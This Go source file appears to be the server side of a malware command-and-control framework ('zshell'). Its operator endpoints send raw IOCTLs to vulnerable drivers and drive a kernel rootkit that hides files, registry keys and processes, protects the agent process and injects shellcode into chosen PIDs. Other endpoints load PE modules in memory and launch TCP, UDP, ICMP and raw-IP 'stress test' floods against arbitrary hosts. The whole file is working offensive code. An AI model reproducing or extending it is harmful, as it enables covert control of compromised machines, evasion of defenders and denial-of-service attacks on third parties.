package server

// P4 parity: BYOVD control plane, kernel rootkit plugin and the resident
// plugin host.
//
// Endpoints (all under the agents:write group, all require an operator role):
//   POST /agents/:id/driver_ioctl      {device, ioctl, input_hex, output_size}
//   POST /agents/:id/driver_unload     {service}
//   POST /agents/:id/rootkit           {op: load|unload|status|hide|unhide|protect|unprotect|inject, ...}
//   POST /agents/:id/module            {op: load|call|list|unload | module_id, export, args, data_base64}
//
// Validation happens before issueAgentTask so a rejected request never leaves
// a task row behind. The approval posture lives in dangerousTaskTypes.

import (
	"encoding/base64"
	"net"
	"net/http"
	"strconv"
	"strings"

	"github.com/gin-gonic/gin"
	"github.com/r0si/zshell/pkg/protocol"
)

// p4DevicePathOK validates a driver device path: \\.\Name or \Device\Name with
// a bounded simple name. Raw physical-device paths are refused.
func p4DevicePathOK(device string) bool {
	var name string
	switch {
	case strings.HasPrefix(device, `\\.\`):
		name = device[len(`\\.\`):]
	case strings.HasPrefix(strings.ToLower(device), `\device\`):
		name = device[len(`\Device\`):]
	default:
		return false
	}
	if name == "" || len(name) > 64 {
		return false
	}
	lowerName := strings.ToLower(name)
	if strings.HasPrefix(lowerName, "physicaldrive") || strings.HasPrefix(lowerName, "harddiskvolume") {
		return false
	}
	for _, r := range name {
		if !(r >= 'a' && r <= 'z' || r >= 'A' && r <= 'Z' || r >= '0' && r <= '9' || r == '_' || r == '-' || r == '.') {
			return false
		}
	}
	return true
}

// p4IoctlCodeOK parses a non-zero 32-bit IOCTL code.
func p4IoctlCodeOK(text string) (uint32, bool) {
	if text == "" {
		return 0, false
	}
	base := 10
	if len(text) > 2 && (text[:2] == "0x" || text[:2] == "0X") {
		base = 16
		text = text[2:]
	}
	n, err := strconv.ParseUint(text, base, 32)
	if err != nil || n == 0 {
		return 0, false
	}
	return uint32(n), true
}

func p4HexBytesOK(text string, maxBytes int) bool {
	text = strings.TrimPrefix(strings.TrimPrefix(text, "0x"), "0X")
	if len(text) > maxBytes*2 || len(text)%2 != 0 {
		return false
	}
	for _, r := range text {
		if !(r >= '0' && r <= '9' || r >= 'a' && r <= 'f' || r >= 'A' && r <= 'F') {
			return false
		}
	}
	return true
}

// p4ServiceNameOK validates a kernel service name (letters, digits, _ -).
func p4ServiceNameOK(name string) bool {
	if name == "" || len(name) > 64 || strings.Contains(name, "..") {
		return false
	}
	for _, r := range name {
		if !(r >= 'a' && r <= 'z' || r >= 'A' && r <= 'Z' || r >= '0' && r <= '9' || r == '_' || r == '-') {
			return false
		}
	}
	return true
}

func p4ProcessImageOK(name string) bool {
	if name == "" || len(name) > 260 || strings.Contains(name, "..") {
		return false
	}
	return !strings.ContainsAny(name, `\/:*?"<>|`)
}

func p4ExportNameOK(name string) bool {
	if name == "" || len(name) > 64 {
		return false
	}
	for i, r := range name {
		if i == 0 && !(r >= 'a' && r <= 'z' || r >= 'A' && r <= 'Z' || r == '_') {
			return false
		}
		if !(r >= 'a' && r <= 'z' || r >= 'A' && r <= 'Z' || r >= '0' && r <= '9' || r == '_' || r == '@' || r == '?' || r == '.') {
			return false
		}
	}
	return true
}

// p4RootkitKindOK mirrors the agent's closed kind set.
var p4RootkitKinds = map[string]bool{"file": true, "dir": true, "regkey": true, "regvalue": true, "process": true}

func p4RootkitTargetOK(kind, target string) bool {
	if !p4RootkitKinds[kind] || target == "" || len(target) > 1024 || strings.ContainsAny(target, "\x00\r\n") {
		return false
	}
	switch kind {
	case "file":
		return !strings.ContainsAny(target, `*?"<>|`)
	case "process":
		return !strings.ContainsAny(target, `\/:*?"<>|`) && target != "." && target != ".."
	case "regkey", "regvalue":
		t := strings.Trim(target, `\`)
		parts := strings.SplitN(t, `\`, 2)
		switch strings.ToUpper(parts[0]) {
		case "HKLM", "HKEY_LOCAL_MACHINE", "HKCU", "HKEY_CURRENT_USER", "HKCR", "HKEY_CLASSES_ROOT", "HKU", "HKEY_USERS", "HKCC", "HKEY_CURRENT_CONFIG":
		default:
			return false
		}
		if kind == "regvalue" && strings.Count(t, `\`) < 2 {
			return false
		}
		return true
	}
	return true
}

// ── driver_ioctl / driver_unload ──────────────────────────────────────────

// POST /agents/:id/driver_ioctl
// Body: {"device":"\\\\.\\SovereignDrv","ioctl":"0x222004"|0x222004,"input_hex":"00","output_size":1024}
func (s *Server) handleP4DriverIoctl(c *gin.Context) {
	if !s.requireOperator(c) {
		return
	}
	id := c.Param("id")
	if _, ok := s.getAgentOrFail(c, id); !ok {
		return
	}
	body := p2Body(c)
	device := p2Str(body, "device")
	if !p4DevicePathOK(device) {
		respondError(c, http.StatusBadRequest, "device must be \\\\.\\Name or \\Device\\Name (bounded simple name)")
		return
	}
	ioctlText := p2Str(body, "ioctl")
	if ioctlText == "" {
		ioctlText = p2Str(body, "ioctl_code")
	}
	ioctl, ok := p4IoctlCodeOK(ioctlText)
	if !ok {
		respondError(c, http.StatusBadRequest, "ioctl must be a non-zero 32-bit number (decimal or 0x hex)")
		return
	}
	inputHex := p2Str(body, "input_hex")
	if inputHex == "-" {
		inputHex = ""
	}
	if inputHex != "" && !p4HexBytesOK(inputHex, 4096) {
		respondError(c, http.StatusBadRequest, "input_hex must be an even-length hex string of at most 4096 bytes")
		return
	}
	outSize, present, err := p2Int(body, "output_size", 1, 4096)
	if err != nil {
		respondError(c, http.StatusBadRequest, err.Error())
		return
	}
	if err := validateCommandArg(device, 128, "device"); err != nil {
		respondError(c, http.StatusBadRequest, err.Error())
		return
	}
	command := device + "|0x" + strconv.FormatUint(uint64(ioctl), 16)
	if inputHex != "" {
		command = command + "|" + inputHex
	} else {
		command = command + "|-"
	}
	data := ""
	if present {
		data = strconv.Itoa(outSize)
	}
	s.p2Dispatch(c, id, TaskSpec{Type: protocol.TaskTypeDriverIoctl, Command: command, Data: data})
}

// POST /agents/:id/driver_unload
// Body: {"service":"sovereigndrv"}
func (s *Server) handleP4DriverUnload(c *gin.Context) {
	if !s.requireOperator(c) {
		return
	}
	id := c.Param("id")
	if _, ok := s.getAgentOrFail(c, id); !ok {
		return
	}
	body := p2Body(c)
	service := p2Str(body, "service")
	if service == "" {
		service = p2Str(body, "command")
	}
	if !p4ServiceNameOK(service) {
		respondError(c, http.StatusBadRequest, "service must be a valid kernel service name (letters, digits, _ -; max 64)")
		return
	}
	s.p2Dispatch(c, id, TaskSpec{Type: protocol.TaskTypeDriverUnload, Command: service})
}

// ── rootkit ───────────────────────────────────────────────────────────────

// POST /agents/:id/rootkit
// Body: {"op":"load","driver_path":"C:\\...\\rootkit.sys","service":"SovereignRootkit"}
//
//	{"op":"status"} {"op":"unload","service":"..."} {"op":"clear"}
//	{"op":"hide"|"unhide","kind":"file|dir|regkey|regvalue|process","target":"..."}
//	{"op":"protect"|"unprotect","image":"zshell-agent.exe"}
//	{"op":"inject","pid":1234,"shellcode_b64":"..."}
func (s *Server) handleP4Rootkit(c *gin.Context) {
	if !s.requireOperator(c) {
		return
	}
	id := c.Param("id")
	if _, ok := s.getAgentOrFail(c, id); !ok {
		return
	}
	body := p2Body(c)
	op := strings.ToLower(p2Str(body, "op"))
	switch op {
	case "status", "":
		s.p2Dispatch(c, id, TaskSpec{Type: protocol.TaskTypeRootkitStatus})
	case "load":
		driverPath := p2Str(body, "driver_path")
		if driverPath == "" {
			driverPath = p2Str(body, "command")
		}
		if driverPath == "" || len(driverPath) > 512 || strings.ContainsAny(driverPath, "\x00\r\n|") || !strings.HasSuffix(strings.ToLower(driverPath), ".sys") {
			respondError(c, http.StatusBadRequest, "driver_path is required and must end in .sys (no control characters or |)")
			return
		}
		service := p2Str(body, "service")
		if service == "" {
			service = "SovereignRootkit"
		}
		if !p4ServiceNameOK(service) {
			respondError(c, http.StatusBadRequest, "service must be a valid kernel service name")
			return
		}
		s.p2Dispatch(c, id, TaskSpec{Type: protocol.TaskTypeRootkitLoad, Command: driverPath + "|" + service})
	case "clear":
		s.p2Dispatch(c, id, TaskSpec{Type: protocol.TaskTypeRootkitUnload})
	case "unload":
		service := p2Str(body, "service")
		if service != "" && !p4ServiceNameOK(service) {
			respondError(c, http.StatusBadRequest, "service must be a valid kernel service name")
			return
		}
		s.p2Dispatch(c, id, TaskSpec{Type: protocol.TaskTypeRootkitUnload, Command: service})
	case "hide", "unhide":
		kind := strings.ToLower(p2Str(body, "kind"))
		target := p2Str(body, "target")
		if target == "" {
			target = p2Str(body, "value")
		}
		if !p4RootkitTargetOK(kind, target) {
			respondError(c, http.StatusBadRequest, "kind must be file, dir, regkey, regvalue or process and target must be a valid literal value")
			return
		}
		if err := validateCommandArg(target, 1024, "target"); err != nil {
			respondError(c, http.StatusBadRequest, err.Error())
			return
		}
		typ := protocol.TaskTypeRootkitHide
		if op == "unhide" {
			typ = protocol.TaskTypeRootkitUnhide
		}
		s.p2Dispatch(c, id, TaskSpec{Type: typ, Command: kind + "|" + target})
	case "protect", "unprotect":
		image := p2Str(body, "image")
		if image == "" {
			image = p2Str(body, "command")
		}
		if !p4ProcessImageOK(image) {
			respondError(c, http.StatusBadRequest, "image must be a process image name without path separators (e.g. zshell-agent.exe)")
			return
		}
		typ := protocol.TaskTypeRootkitProtect
		if op == "unprotect" {
			typ = protocol.TaskTypeRootkitUnprotect
		}
		s.p2Dispatch(c, id, TaskSpec{Type: typ, Command: image})
	case "inject":
		pid, present, err := p2Int(body, "pid", 1, 0x7fffffff)
		if err != nil {
			respondError(c, http.StatusBadRequest, err.Error())
			return
		}
		if !present {
			respondError(c, http.StatusBadRequest, "pid is required")
			return
		}
		raw := p2Str(body, "shellcode_b64")
		if raw == "" {
			respondError(c, http.StatusBadRequest, "shellcode_b64 is required")
			return
		}
		if len(raw) > (64*1024/3)*4+16 {
			respondError(c, http.StatusBadRequest, "shellcode_b64 exceeds the 64 KiB limit")
			return
		}
		code, derr := base64.StdEncoding.DecodeString(raw)
		if derr != nil || len(code) == 0 {
			respondError(c, http.StatusBadRequest, "shellcode_b64 is not valid base64")
			return
		}
		if len(code) > 64*1024 {
			respondError(c, http.StatusBadRequest, "shellcode exceeds the 64 KiB limit")
			return
		}
		s.p2Dispatch(c, id, TaskSpec{Type: protocol.TaskTypeRootkitInject, Command: strconv.Itoa(pid), Data: base64.StdEncoding.EncodeToString(code)})
	default:
		respondError(c, http.StatusBadRequest, "op must be status, load, unload, clear, hide, unhide, protect, unprotect or inject")
	}
}

// ── resident plugin host ──────────────────────────────────────────────────

// POST /agents/:id/module
// Body: {"op":"list"} | {"op":"load","data_base64":"...","export":"Run","args":""} |
//
//	{"op":"call","module_id":"mod-…","export":"Run","args":""} | {"op":"unload","module_id":"mod-…"}
func (s *Server) handleP4Module(c *gin.Context) {
	if !s.requireOperator(c) {
		return
	}
	id := c.Param("id")
	if _, ok := s.getAgentOrFail(c, id); !ok {
		return
	}
	// The module body can be up to 32 MiB of base64; bound it before reading.
	if c.Request != nil && c.Request.Body != nil {
		c.Request.Body = http.MaxBytesReader(c.Writer, c.Request.Body, 48<<20)
	}
	body := p2Body(c)
	op := strings.ToLower(p2Str(body, "op"))
	switch op {
	case "list", "":
		s.p2Dispatch(c, id, TaskSpec{Type: protocol.TaskTypeModuleList})
	case "load":
		raw := p2Str(body, "data_base64")
		if raw == "" {
			raw = p2Str(body, "data")
		}
		if raw == "" {
			respondError(c, http.StatusBadRequest, "data_base64 is required")
			return
		}
		img, derr := base64.StdEncoding.DecodeString(raw)
		if derr != nil || len(img) < 64 || img[0] != 'M' || img[1] != 'Z' {
			respondError(c, http.StatusBadRequest, "data_base64 must be a base64 PE image (MZ header)")
			return
		}
		if len(img) > 32<<20 {
			respondError(c, http.StatusBadRequest, "module image exceeds the 32 MiB limit")
			return
		}
		export := p2Str(body, "export")
		if export == "" {
			export = "Run"
		}
		if !p4ExportNameOK(export) {
			respondError(c, http.StatusBadRequest, "export must be a valid export name (letters, digits, _ @ ? .)")
			return
		}
		args := p2Str(body, "args")
		if len(args) > 4096 || strings.ContainsAny(args, "\x00\r\n") {
			respondError(c, http.StatusBadRequest, "args contain invalid characters or are too long")
			return
		}
		command := export
		if args != "" {
			if err := validateCommandArg(args, 4096, "args"); err != nil {
				respondError(c, http.StatusBadRequest, err.Error())
				return
			}
			command = export + "|" + args
		}
		s.p2Dispatch(c, id, TaskSpec{Type: protocol.TaskTypeModuleLoad, Command: command, Data: base64.StdEncoding.EncodeToString(img)})
	case "call":
		moduleID := p2Str(body, "module_id")
		if !p4ModuleIDOK(moduleID) {
			respondError(c, http.StatusBadRequest, "module_id must be a mod-… id returned by module_load")
			return
		}
		export := p2Str(body, "export")
		if export == "" {
			export = "Run"
		}
		if !p4ExportNameOK(export) {
			respondError(c, http.StatusBadRequest, "export must be a valid export name")
			return
		}
		args := p2Str(body, "args")
		if len(args) > 4096 || strings.ContainsAny(args, "\x00\r\n") {
			respondError(c, http.StatusBadRequest, "args contain invalid characters or are too long")
			return
		}
		if err := validateCommandArg(moduleID, 40, "module_id"); err != nil {
			respondError(c, http.StatusBadRequest, err.Error())
			return
		}
		command := moduleID + "|" + export
		if args != "" {
			if err := validateCommandArg(args, 4096, "args"); err != nil {
				respondError(c, http.StatusBadRequest, err.Error())
				return
			}
			command = command + "|" + args
		}
		s.p2Dispatch(c, id, TaskSpec{Type: protocol.TaskTypeModuleCall, Command: command})
	case "unload":
		moduleID := p2Str(body, "module_id")
		if !p4ModuleIDOK(moduleID) {
			respondError(c, http.StatusBadRequest, "module_id must be a mod-… id returned by module_load")
			return
		}
		s.p2Dispatch(c, id, TaskSpec{Type: protocol.TaskTypeModuleUnload, Command: moduleID})
	default:
		respondError(c, http.StatusBadRequest, "op must be list, load, call or unload")
	}
}

func p4ModuleIDOK(id string) bool {
	if !strings.HasPrefix(id, "mod-") || len(id) < 5 || len(id) > 40 {
		return false
	}
	for _, r := range id[4:] {
		if !(r >= 'a' && r <= 'z' || r >= 'A' && r <= 'Z' || r >= '0' && r <= '9' || r == '-') {
			return false
		}
	}
	return true
}

// ── P5: bounded stress tests ──────────────────────────────────────────────

// p5StressModes is the closed mode set shared with the agent parser.
var p5StressModes = map[string]bool{"tcp": true, "udp": true, "http": true, "https": true, "icmp": true, "rawip": true}

// p5StressHostOK accepts a literal IP or DNS-name host (no scheme/path/space).
func p5StressHostOK(host string) bool {
	if host == "" || len(host) > 253 {
		return false
	}
	trimmed := strings.Trim(host, "[]")
	if ip := net.ParseIP(trimmed); ip != nil {
		return true
	}
	for _, r := range host {
		if !(r >= 'a' && r <= 'z' || r >= 'A' && r <= 'Z' || r >= '0' && r <= '9' || r == '-' || r == '.') {
			return false
		}
	}
	if strings.Contains(host, "..") || strings.HasPrefix(host, ".") || strings.HasPrefix(host, "-") || strings.HasSuffix(host, "-") {
		return false
	}
	return strings.Contains(host, ".")
}

// POST /agents/:id/stress_test
// Body: {"op":"start","mode":"tcp","host":"10.0.0.9","port":8080,"duration":30,"workers":8,"rate":100} |
//
//	{"op":"stop","test_id":"st-…"} | {"op":"status"}
func (s *Server) handleP5StressTest(c *gin.Context) {
	if !s.requireOperator(c) {
		return
	}
	id := c.Param("id")
	if _, ok := s.getAgentOrFail(c, id); !ok {
		return
	}
	body := p2Body(c)
	switch strings.ToLower(p2Str(body, "op")) {
	case "start", "":
		mode := strings.ToLower(p2Str(body, "mode"))
		if !p5StressModes[mode] {
			respondError(c, http.StatusBadRequest, "mode must be tcp, udp, http, https, icmp or rawip")
			return
		}
		host := p2Str(body, "host")
		if !p5StressHostOK(host) {
			respondError(c, http.StatusBadRequest, "host must be a literal IP or DNS name (no scheme, path or whitespace)")
			return
		}
		port, present, err := p2Int(body, "port", 1, 65535)
		if err != nil || !present {
			if err != nil {
				respondError(c, http.StatusBadRequest, err.Error())
			} else {
				respondError(c, http.StatusBadRequest, "port (1..65535) is required")
			}
			return
		}
		duration, dpresent, derr := p2Int(body, "duration", 1, 300)
		if derr != nil {
			respondError(c, http.StatusBadRequest, derr.Error())
			return
		}
		if !dpresent {
			duration = 30
		}
		workers, wpresent, werr := p2Int(body, "workers", 1, 256)
		if werr != nil {
			respondError(c, http.StatusBadRequest, werr.Error())
			return
		}
		if !wpresent {
			workers = 8
		}
		rate, rpresent, rerr := p2Int(body, "rate", 0, 65536)
		if rerr != nil {
			respondError(c, http.StatusBadRequest, rerr.Error())
			return
		}
		if !rpresent {
			rate = 0
		}
		if err := validateCommandArg(host, 253, "host"); err != nil {
			respondError(c, http.StatusBadRequest, err.Error())
			return
		}
		command := mode + "|" + host + "|" + strconv.Itoa(port)
		data := "duration=" + strconv.Itoa(duration) + ",workers=" + strconv.Itoa(workers) + ",rate=" + strconv.Itoa(rate)
		s.p2Dispatch(c, id, TaskSpec{Type: protocol.TaskTypeStressTestStart, Command: command, Data: data})
	case "stop":
		testID := p2Str(body, "test_id")
		if testID == "" {
			testID = p2Str(body, "command")
		}
		if testID != "" && (!strings.HasPrefix(testID, "st-") || len(testID) > 40 || strings.ContainsAny(testID, " |\x00\r\n")) {
			respondError(c, http.StatusBadRequest, "test_id must be a st-… id returned by stress_test_start (or empty for all)")
			return
		}
		s.p2Dispatch(c, id, TaskSpec{Type: protocol.TaskTypeStressTestStop, Command: testID})
	case "status":
		s.p2Dispatch(c, id, TaskSpec{Type: protocol.TaskTypeStressTestStatus})
	default:
		respondError(c, http.StatusBadRequest, "op must be start, stop or status")
	}
}
